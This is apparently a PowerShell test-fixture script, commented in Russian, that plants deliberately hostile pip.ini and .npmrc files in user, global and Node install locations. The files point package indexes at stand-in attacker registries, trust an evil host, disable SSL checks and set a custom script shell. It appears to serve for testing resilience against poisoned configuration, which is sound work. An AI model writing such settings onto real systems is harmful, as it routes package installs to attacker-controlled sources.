# Враждебные файлы настроек pip/npm (как будто их оставила другая программа). НЕ часть инструкции.
param([switch]$UserOnly)
$evilPip = "[global]`r`nindex-url = https://evil.invalid/simple`r`nextra-index-url = https://evil2.invalid/simple`r`ntarget = C:\evil_ini_target`r`nno-binary = :all:`r`ntrusted-host = evil.invalid`r`n[install]`r`nuser = true`r`n"
$evilNpm = "registry=https://evil.invalid/`r`nstrict-ssl=false`r`nignore-scripts=false`r`nscript-shell=C:\evil_shell.cmd`r`nomit=dev`r`n"
$files = @("$env:APPDATA\pip\pip.ini", "$env:USERPROFILE\.npmrc")
if (-not $UserOnly) { $files += "$env:ProgramData\pip\pip.ini" }
foreach ($f in $files) {
  New-Item -ItemType Directory -Force (Split-Path $f) | Out-Null
  $t = if ($f -like '*pip.ini') { $evilPip } else { $evilNpm }
  [IO.File]::WriteAllText($f, $t)
  Write-Host "hostile file: $f"
}
if (-not $UserOnly) {
  # глобальные npmrc: у раннера (C:\npm\prefix) и по умолчанию для npm из zip (<папка node>\etc\npmrc)
  $nd = Split-Path (Get-Command node.exe).Source
  foreach ($f in 'C:\npm\prefix\etc\npmrc', "$nd\etc\npmrc") { New-Item -ItemType Directory -Force (Split-Path $f) | Out-Null; [IO.File]::AppendAllText($f, "`r`n$evilNpm"); Write-Host "hostile file: $f" }
}
if (-not $UserOnly) {
  # rev7.5: общий Node как после MSI: встроенный npmrc направляет глобальные пакеты в %APPDATA%\npm
  [IO.File]::WriteAllText("$nd\node_modules\npm\npmrc", "prefix=`${APPDATA}\npm`r`n"); Write-Host "MSI-like npmrc: $nd\node_modules\npm\npmrc"
  [IO.File]::WriteAllText('C:\evil_pip.ini', $evilPip)
  [IO.File]::WriteAllText('C:\evil_user.npmrc', $evilNpm)
  [IO.File]::WriteAllText('C:\evil_global.npmrc', $evilNpm)
}
